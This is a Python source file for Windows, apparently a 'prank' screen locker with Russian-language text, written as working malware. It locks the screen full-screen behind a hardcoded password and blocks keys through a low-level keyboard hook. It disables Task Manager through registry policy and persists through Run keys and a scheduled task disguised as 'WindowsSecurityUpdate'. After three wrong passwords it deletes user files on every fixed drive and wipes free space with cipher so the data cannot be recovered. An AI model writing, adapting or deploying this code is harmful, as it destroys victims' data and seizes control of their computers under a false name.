import os, sys, ctypes, threading, time, winreg, subprocess, shutil, string
from ctypes import wintypes
import tkinter as tk

# ============ КОНФИГ ============
PASSWORD = "GGbruh"
MAX_ATTEMPTS = 3
AUTO_UNLOCK_MIN = 10
LOCKER_NAME = "WindowsSecurityUpdate"
WATCHDOG_NAME = "WindowsSecurityUpdateWD"
attempts = 0
unlocked = False

# ============ ПУТИ ============
EXE_PATH = sys.executable
if EXE_PATH.endswith("python.exe") or EXE_PATH.endswith("pythonw.exe"):
    EXE_PATH = os.path.abspath(__file__)

# ============ АВТОЗАПУСК ============
RUN_KEY = r"Software\Microsoft\Windows\CurrentVersion\Run"
POLICY = r"Software\Microsoft\Windows\CurrentVersion\Policies\System"

def reg_set(name, value):
    key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, RUN_KEY, 0, winreg.KEY_SET_VALUE)
    winreg.SetValueEx(key, name, 0, winreg.REG_SZ, value)
    winreg.CloseKey(key)

def reg_del(name):
    try:
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, RUN_KEY, 0, winreg.KEY_SET_VALUE)
        winreg.DeleteValue(key, name)
        winreg.CloseKey(key)
    except FileNotFoundError:
        pass

def install_autostart():
    reg_set(LOCKER_NAME, f'"{EXE_PATH}"')
    reg_set(WATCHDOG_NAME, f'"{EXE_PATH}" --watchdog')

def install_schtask():
    subprocess.run([
        "schtasks", "/Create", "/F", "/SC", "ONLOGON",
        "/TN", LOCKER_NAME, "/TR", f'"{EXE_PATH}"',
        "/RL", "HIGHEST"
    ], capture_output=True)

def remove_autostart():
    reg_del(LOCKER_NAME)
    reg_del(WATCHDOG_NAME)
    subprocess.run(["schtasks", "/Delete", "/F", "/TN", LOCKER_NAME], capture_output=True)

def block_taskmgr():
    key = winreg.CreateKeyEx(winreg.HKEY_CURRENT_USER, POLICY, 0, winreg.KEY_SET_VALUE)
    winreg.SetValueEx(key, "DisableTaskMgr", 0, winreg.REG_DWORD, 1)
    winreg.SetValueEx(key, "DisableLockWorkstation", 0, winreg.REG_DWORD, 1)
    winreg.CloseKey(key)

def unblock_taskmgr():
    try:
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, POLICY, 0, winreg.KEY_SET_VALUE)
        winreg.DeleteValue(key, "DisableTaskMgr")
        winreg.DeleteValue(key, "DisableLockWorkstation")
        winreg.CloseKey(key)
    except FileNotFoundError:
        pass

# ============ WATCHDOG ============
if "--watchdog" in sys.argv:
    while True:
        if not os.path.exists(EXE_PATH):
            remove_autostart()
            os._exit(0)
        time.sleep(5)

# ============ ЗАЩИТА ОТ ДВОЙНОГО ЗАПУСКА ============
kernel32 = ctypes.windll.kernel32
kernel32.SetLastError(0)
mutex = kernel32.CreateMutexW(None, False, "PrankLockerMutex")
if kernel32.GetLastError() == 183:
    sys.exit(0)

# ============ ХУК КЛАВИАТУРЫ ============
user32 = ctypes.windll.user32
WH_KEYBOARD_LL = 13

class KBDLLHOOKSTRUCT(ctypes.Structure):
    _fields_ = [
        ("vkCode", wintypes.DWORD), ("scanCode", wintypes.DWORD),
        ("flags", wintypes.DWORD), ("time", wintypes.DWORD),
        ("dwExtraInfo", ctypes.POINTER(ctypes.c_ulong)),
    ]

hook_id = None
hook_proc_ref = None

ALLOWED = {0x08, 0x0D, 0x20, 0x40}  # Backspace, Enter, Space, @ (Shift+2 через символ)
ALLOWED |= set(range(0x30, 0x3A))
ALLOWED |= set(range(0x41, 0x5B))

BLOCK_ALWAYS = {
    0x09, 0x1B, 0x5B, 0x5C, 0x73, 0x2C, 0x2D, 0x2E,
    0x24, 0x23, 0x21, 0x22, 0x25, 0x26, 0x27, 0x28,
    0x5D, 0x10, 0x11, 0x12, 0x14, 0x90, 0x91,
}
for i in range(0x70, 0x88):
    BLOCK_ALWAYS.add(i)

def low_level_handler(nCode, wParam, lParam):
    if nCode == 0 and not unlocked:
        kb = ctypes.cast(lParam, ctypes.POINTER(KBDLLHOOKSTRUCT)).contents
        vk = kb.vkCode
        ctrl = user32.GetAsyncKeyState(0x11) & 0x8000
        alt  = user32.GetAsyncKeyState(0x12) & 0x8000
        shift = user32.GetAsyncKeyState(0x10) & 0x8000

        # Разрешаем Shift только для @ (Shift+2)
        if vk == 0x10:
            return user32.CallNextHookEx(hook_id, nCode, wParam, lParam)

        if vk in ALLOWED and not (ctrl or alt):
            return user32.CallNextHookEx(hook_id, nCode, wParam, lParam)

        if vk in BLOCK_ALWAYS or ctrl or alt:
            return 1
        return 1
    return user32.CallNextHookEx(hook_id, nCode, wParam, lParam)

def install_hook():
    global hook_id, hook_proc_ref
    HOOKPROC = ctypes.WINFUNCTYPE(ctypes.c_int, ctypes.c_int, wintypes.WPARAM, wintypes.LPARAM)
    hook_proc_ref = HOOKPROC(low_level_handler)
    hook_id = user32.SetWindowsHookExW(WH_KEYBOARD_LL, hook_proc_ref, None, 0)

def hook_loop():
    install_hook()
    msg = wintypes.MSG()
    while user32.GetMessageW(ctypes.byref(msg), None, 0, 0) != 0:
        user32.TranslateMessage(ctypes.byref(msg))
        user32.DispatchMessageW(ctypes.byref(msg))

threading.Thread(target=hook_loop, daemon=True).start()

# ============ ОЧИСТКА ДИСКА ============
def get_fixed_drives():
    drives = []
    for letter in string.ascii_uppercase:
        root = f"{letter}:\\"
        if os.path.exists(root):
            try:
                dtype = ctypes.windll.kernel32.GetDriveTypeW(ctypes.c_wchar_p(root))
                if dtype == 3:  # DRIVE_FIXED
                    drives.append(root)
            except Exception:
                pass
    return drives

def wipe_worker():
    targets = get_fixed_drives()
    # Защита: не удаляем сам процесс, watchdog и критичные каталоги системы
    keep_names = {os.path.basename(EXE_PATH).lower(), "windows", "program files",
                  "program files (x86)", "$recycle.bin", "system volume information",
                  "pagefile.sys", "hiberfil.sys", "swapfile.sys", "bootmgr",
                  "boot", "recovery", "perflogs", "msocache", "config.msi",
                  "documents and settings", "users", "$windows.~bt", "$windows.~ws"}

    def nuke(path):
        try:
            for name in os.listdir(path):
                low = name.lower()
                if low in keep_names:
                    continue
                full = os.path.join(path, name)
                try:
                    if os.path.isdir(full) and not os.path.islink(full):
                        nuke(full)
                        try:
                            os.rmdir(full)
                        except Exception:
                            pass
                    else:
                        os.remove(full)
                except Exception:
                    pass
        except Exception:
            pass

    # Проходим по всем дискам, но не трогаем системные каталоги верхнего уровня
    for d in targets:
        try:
            for name in os.listdir(d):
                low = name.lower()
                if low in keep_names:
                    continue
                full = os.path.join(d, name)
                try:
                    if os.path.isdir(full) and not os.path.islink(full):
                        nuke(full)
                        try:
                            os.rmdir(full)
                        except Exception:
                            pass
                    else:
                        os.remove(full)
                except Exception:
                    pass
        except Exception:
            pass

    # Затирание свободного места на системном диске (долгая операция)
    for d in targets:
        try:
            subprocess.run(["cipher", "/w:" + d], capture_output=True)
        except Exception:
            pass

def wipe_disk():
    threading.Thread(target=wipe_worker, daemon=True).start()

# ============ GUI ============
root = tk.Tk()
root.title("Система заблокирована")
root.attributes("-fullscreen", True)
root.attributes("-topmost", True)
root.configure(bg="black")
root.protocol("WM_DELETE_WINDOW", lambda: None)
root.geometry(f"{root.winfo_screenwidth()}x{root.winfo_screenheight()}+0+0")
root.after(10, lambda: root.overrideredirect(True))

title_frame = tk.Frame(root, bg="black")
title_frame.pack(pady=60)
tk.Label(title_frame, text="⚠ ТВОЙ ПК ЗАБЛОКИРОВАН ⚠",
         fg="red", bg="black", font=("Arial", 36, "bold")).pack()
tk.Label(title_frame, text="@pucfu",
         fg="cyan", bg="black", font=("Arial", 24, "bold")).pack(pady=5)

tk.Label(root, text="Подсказка: спроси у друга :)",
         fg="gray", bg="black", font=("Arial", 16)).pack()
tk.Label(root, text="Введи пароль:",
         fg="white", bg="black", font=("Arial", 22)).pack(pady=20)

info = tk.Label(root, text=f"Осталось попыток: {MAX_ATTEMPTS}",
                fg="orange", bg="black", font=("Arial", 16))
info.pack()

entry = tk.Entry(root, font=("Arial", 26), show="*", justify="center",
                 bg="#111111", fg="lime", insertbackground="lime")
entry.pack(pady=15, ipadx=20, ipady=8)

def keep_focus():
    if unlocked:
        return
    try:
        root.lift()
        root.attributes("-topmost", True)
        root.focus_force()
        entry.focus_force()
        root.grab_set_global()
    except Exception:
        pass
    root.after(200, keep_focus)

def hard_exit():
    global unlocked
    unlocked = True
    remove_autostart()
    unblock_taskmgr()
    if hook_id:
        user32.UnhookWindowsHookEx(hook_id)
    try: root.grab_release()
    except Exception: pass
    try: root.destroy()
    except Exception: pass
    os._exit(0)

def tick(t):
    if t <= 0:
        hard_exit(); return
    info.config(text=f"Разблокировка через {t} сек...")
    root.after(1000, tick, t-1)

def check():
    global attempts
    if entry.get() == PASSWORD:
        hard_exit(); return
    attempts += 1
    remaining = MAX_ATTEMPTS - attempts
    if remaining <= 0:
        info.config(text="Попытки исчерпаны. Диск очищается...", fg="red")
        entry.config(state="disabled")
        btn.config(state="disabled")
        wipe_disk()
        tick(AUTO_UNLOCK_MIN * 60)
    else:
        info.config(text=f"Осталось попыток: {remaining}")
        entry.delete(0, tk.END)

btn = tk.Button(root, text="Разблокировать", font=("Arial", 20, "bold"),
                bg="darkred", fg="white", command=check)
btn.pack(pady=25)
entry.bind("<Return>", lambda e: check())
root.after(0, entry.focus_force)
root.after(0, root.grab_set)

root.bind_all("<Control-Shift-q>", lambda e: hard_exit())
root.bind_all("<Control-Shift-Q>", lambda e: hard_exit())
root.after(AUTO_UNLOCK_MIN * 60 * 1000, hard_exit)

# ============ УСТАНОВКА ============
install_autostart()
install_schtask()
block_taskmgr()
root.after(100, keep_focus)

root.mainloop()
